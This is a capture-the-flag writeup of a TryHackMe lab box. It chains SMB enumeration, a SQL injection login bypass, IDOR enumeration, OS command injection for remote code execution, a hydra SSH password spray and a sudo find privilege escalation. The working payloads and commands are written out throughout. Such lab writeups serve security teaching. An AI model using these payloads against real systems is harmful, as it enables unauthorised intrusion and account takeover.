# TryHackMe — Operation Promotion Writeup

## Overview

A full-chain penetration test against **RecruitCorp**, a small recruiting firm. No single vulnerability was enough for compromise — the box required chaining several low/medium issues: anonymous SMB access, a SQL injection login bypass, insecure direct object enumeration exposing a hidden endpoint, OS command injection for remote code execution, credential disclosure in a config file, password profiling to recover an SSH login, and finally an unsafe `sudo` rule for root.

- **Room:** Operation Promotion (RecruitCorp / "Hadron Security" engagement)
- **Difficulty:** Easy / Medium
- **Target services:** SSH (22), Apache web portal (80), Samba SMB (139/445)

---

## Step 1: Reconnaissance — Ports, Web & SMB

Initial service scan:

```bash
nmap -sC -sV <TARGET_IP>
```

|Port|Service|Version|Notes|
|---|---|---|---|
|22|SSH|OpenSSH 9.6p1 (Ubuntu)|Needs creds|
|80|HTTP|Apache 2.4.58|"RecruitCorp - Careers Portal". robots.txt disallows `/admin/`|
|139/445|SMB|Samba 4.6.2|"RecruitCorp File Services"|

**Web directory enumeration:**

```bash
gobuster dir -u http://<TARGET_IP> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip
```

Notable results: `/admin/` (301, login panel), `/config` (403), `/index.php` (site is PHP).

**SMB enumeration (anonymous / null session):**

```bash
smbclient -L //<TARGET_IP> -N
smbmap -H <TARGET_IP>
```

A `public` share was **readable with no credentials**, but contained only a decoy `README.txt` ("Nothing to see here yet"). `enum4linux -A` returned no users. SMB was a dead end for loot — but confirmed the box's weak password policy (min length 5, no complexity, no lockout).

---

## Step 2: SQL Injection — Admin Login Bypass

The admin panel at `/admin/index.php` was a plain PHP login (fields `username` / `password`, POST to `/admin/`). It was vulnerable to a classic authentication bypass:

```
Username: admin' -- -
Password: (anything)
```

The `admin' -- -` payload closes the username string and comments out the rest of the query (including the password check), logging straight into the internal dashboard.

---

## Step 3: User Enumeration — Discovering a Hidden Endpoint

The dashboard contained a user-lookup feature:

```
/admin/users/lookup.php?id=1
```

Testing this parameter with sqlmap showed it was **not** injectable — the backend cast the input with `intval()`, so it accepted numbers only. However, the lookup still returned a user record per id, so the ids were walked to enumerate accounts:

```bash
for i in $(seq 1 20); do
  curl -s "http://<TARGET_IP>/admin/users/lookup.php?id=$i" \
    -b "PHPSESSID=<session>"
done
```

`id=7` revealed the key finding:

```
Username: sysmaint   Role: system
Notes: Service account for /admin/sysmaint-checks/ping.php. Do not disable.
```

This exposed a **hidden maintenance endpoint** not linked anywhere in the UI.

---

## Step 4: OS Command Injection — Remote Code Execution

The hidden `ping.php` accepted a `host` parameter and ran a real `ping`:

```
/admin/sysmaint-checks/ping.php?host=127.0.0.1
```

The parameter was injectable via **command substitution**. Shell metacharacters had to be URL-encoded, and because the output was reflected inside `ping`'s "Name or service not known" error, single-token payloads worked cleanly (spaces broke the request, so `${IFS}` substituted for spaces):

```bash
# $(id) — url-encoded as %24%28id%29
curl -s "http://<TARGET_IP>/admin/sysmaint-checks/ping.php?host=127.0.0.1%24%28id%29" \
  -b "PHPSESSID=<session>"
# → ping: groups=33(www-data): Name or service not known
```

RCE confirmed as `www-data`. This was leveraged into a reverse shell (a busybox/bash callback delivered through the same substitution), and the shell was upgraded to a full PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# Ctrl-Z → stty raw -echo; fg
```

---

## Step 5: Credential Discovery — Config File

From the `www-data` shell, the web root was explored and a database config file was found:

```bash
cat /var/www/html/config/db.conf
```

```ini
# RecruitCorp application database config
db_host=localhost
db_name=recruitcorp
db_user=jford
db_pass_hash=$2b$10$QzkXmGndA2cQLozO3xAN6eWKrl6ZXyzhYTJNF67exOmTmN5oVSEfq
db_engine=sqlite3
```

This exposed a system username (`jford`) and a **bcrypt** password hash.

---

## Step 6: Password Profiling — SSH Access as jford

Bcrypt is deliberately slow, and the password was not in common wordlists — cracking the hash directly was the wrong approach. Instead, **password profiling** was used: the careers site prominently advertised a **"Spring 2026 Hiring Drive"**, so the password was likely built from that seasonal theme.

A small, targeted wordlist was generated from the site's theme words (seasons + company + year variations), then sprayed against SSH:

```bash
# seed with site theme words (both cases), mutate lightly with year + symbols
# → produces Spring2026, spring2026!, Spring@2026, etc. (a few hundred candidates)
hydra -vV -t 4 -l jford -P wordlist.txt <TARGET_IP> ssh
```

Result:

```
[22][ssh] host: <TARGET_IP>   login: jford   password: spring2026!
```

> **Key detail:** keep spray lists _small_ for SSH. An oversized mutation list (hundreds of thousands of lines) would take days at SSH's slow per-attempt rate. A few hundred targeted candidates finished in under a minute.

SSH login as `jford` granted the **user flag**.

---

## Step 7: Privilege Escalation — Unsafe sudo Rule

Checking sudo permissions:

```bash
sudo -l
```

```
User jford may run the following commands on recruitcorp:
    (root) NOPASSWD: /usr/bin/find
```

`find` can execute arbitrary commands via `-exec`, and running it through `sudo` executes that command as **root** (a standard GTFOBins technique):

```bash
sudo find . -exec /bin/bash \; -quit
id
# → uid=0(root) gid=0(root) groups=0(root)
```

> **Common pitfall:** the `sudo` prefix is what makes this work. Running `find . -exec /bin/bash \;` _without_ `sudo` just spawns a shell as the current user.

### Reading the Root Flag

```bash
cat /root/root.txt
```

**User flag:** `THM{...}` **Root flag:** `THM{...}`

---

## Exploitation Chain

```
Recon (nmap + gobuster + SMB enum)
    ↓
Anonymous SMB read (decoy) + weak password policy noted
    ↓
SQL injection login bypass (admin' -- -)  →  admin dashboard
    ↓
IDOR user enumeration (lookup.php?id=)  →  hidden ping.php endpoint
    ↓
OS command injection (ping.php host param)  →  RCE as www-data
    ↓
Config file disclosure (db.conf → jford username + bcrypt hash)
    ↓
Password profiling (site theme "Spring 2026") + hydra SSH spray  →  jford  →  user flag
    ↓
Unsafe sudo rule (NOPASSWD /usr/bin/find)  →  root  →  root flag
```

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|Anonymous SMB access|`public` share|Information exposure (low)|
|SQL injection (login)|`/admin/` login form|Authentication bypass|
|Insecure direct object reference|`lookup.php?id=`|User enumeration → hidden endpoint disclosure|
|OS command injection|`ping.php` host param|RCE as www-data|
|Sensitive data in config file|`/var/www/html/config/db.conf`|Credential (hash) disclosure|
|Weak / predictable password|jford SSH account|Foothold via password profiling|
|Unsafe sudo configuration|`NOPASSWD: /usr/bin/find`|Privilege escalation to root|

---

## Key Takeaways

- **Enumerate every id, not just id=1.** The whole path opened up because walking `lookup.php?id=` revealed a hidden maintenance endpoint that was never linked in the UI. IDOR is as much a recon tool as it is a vulnerability.
- **A blocked injection point isn't the end.** `lookup.php` was `intval()`-protected and not injectable — but it still leaked data that led to the real RCE. Don't tunnel-vision on one parameter.
- **URL-encode command-injection payloads.** Empty responses were misleading: raw spaces and metacharacters broke the request. Encoding (`%24%28...%29`) and `${IFS}` for spaces made the injection work.
- **Never pass secrets through readable config files.** `db.conf` handed over a username and hash to any code-execution foothold.
- **Match the wordlist to the target, not the other way around.** Bcrypt won't fall to rockyou in reasonable time. The site's own "Spring 2026" branding was the password seed — password profiling (context-specific mutation + spray) beat brute force.
- **Keep SSH spray lists small.** SSH auth is slow (a few tries/sec). A tight few-hundred-word themed list wins in seconds; a million-line mutation list would take days.
- **Restrict `sudo` binaries.** `find` (and dozens of others on GTFOBins) trivially escalate to root when allowed via `sudo`. Least-privilege sudo rules — or none — close this instantly.